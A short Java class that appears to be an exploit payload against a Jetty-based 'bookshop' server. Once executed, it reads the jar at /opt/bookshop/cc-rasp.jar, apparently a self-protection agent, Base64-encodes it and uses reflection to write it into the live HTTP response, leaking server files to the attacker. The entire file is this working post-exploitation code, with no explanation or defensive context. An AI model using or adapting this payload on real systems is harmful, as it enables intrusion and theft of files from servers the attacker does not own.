import java.nio.file.*;
import java.util.Base64;

public class ReadJar {
  static final String PATH = "/opt/bookshop/cc-rasp.jar";
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    echo(Base64.getEncoder().encodeToString(Files.readAllBytes(Paths.get(PATH))));
  }
}
